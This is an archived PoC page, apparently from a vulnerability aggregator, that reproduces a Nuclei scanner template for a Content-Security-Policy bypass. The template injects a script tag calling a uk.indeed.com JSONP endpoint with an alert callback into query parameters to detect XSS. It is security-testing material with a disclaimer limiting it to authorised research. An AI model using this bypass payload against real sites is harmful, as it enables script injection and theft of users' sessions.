---
title: 'indeed-uk-csp-bypass: Content-Security-Policy Bypass - Indeed UK'
cve: ''
severity: 中危
type: ''
vendor: ''
product: indeed-uk-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/indeed-uk-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/soP571LT9p0SvE_D1aIPTJIS70MRWP-mSZt12D8nL4RsjHdzQ6lbndF6mn2gkdtwdWIR_dfmb_dh4ELHpCNwgphERb_Gs47cu0_4lmSpw9pi2w
references:
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://payatu.com/blog/content-security-policy/
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://github.com/renniepak/CSPBypass
- https://infosecwriteups.com/csp-more-like-cant-stop-payloads-bypassing-csp-to-xss-like-a-pro-90d27c2c3a40
---

# indeed-uk-csp-bypass: Content-Security-Policy Bypass - Indeed UK

> 数据来源：[BiuPoC](https://poc.biu.life/ti/soP571LT9p0SvE_D1aIPTJIS70MRWP-mSZt12D8nL4RsjHdzQ6lbndF6mn2gkdtwdWIR_dfmb_dh4ELHpCNwgphERb_Gs47cu0_4lmSpw9pi2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：indeed-uk-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: indeed-uk-csp-bypass

info:
  name: Content-Security-Policy Bypass - Indeed UK
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,indeed-uk,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "indeed.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: indeed_uk_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://uk.indeed.com/m/newjobs?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "indeed_uk_csp_xss == true"
# digest: 490a0046304402203b81abbab62f4358eeb2f1135ac9459d9b384255f563508f2dea30784574e1f4022034c249ea50f7d6ac115d61b3d0f94dde0570adf383de2ca189ddd2b3ec20e33d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_indeed-uk-csp-bypass-content-security-policy-bypass-indeed-uk.yaml`](../../pocs/2025/2025_indeed-uk-csp-bypass-content-security-policy-bypass-indeed-uk.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/indeed-uk-csp-bypass.yaml
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://payatu.com/blog/content-security-policy/
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://github.com/renniepak/CSPBypass
- https://infosecwriteups.com/csp-more-like-cant-stop-payloads-bypassing-csp-to-xss-like-a-pro-90d27c2c3a40
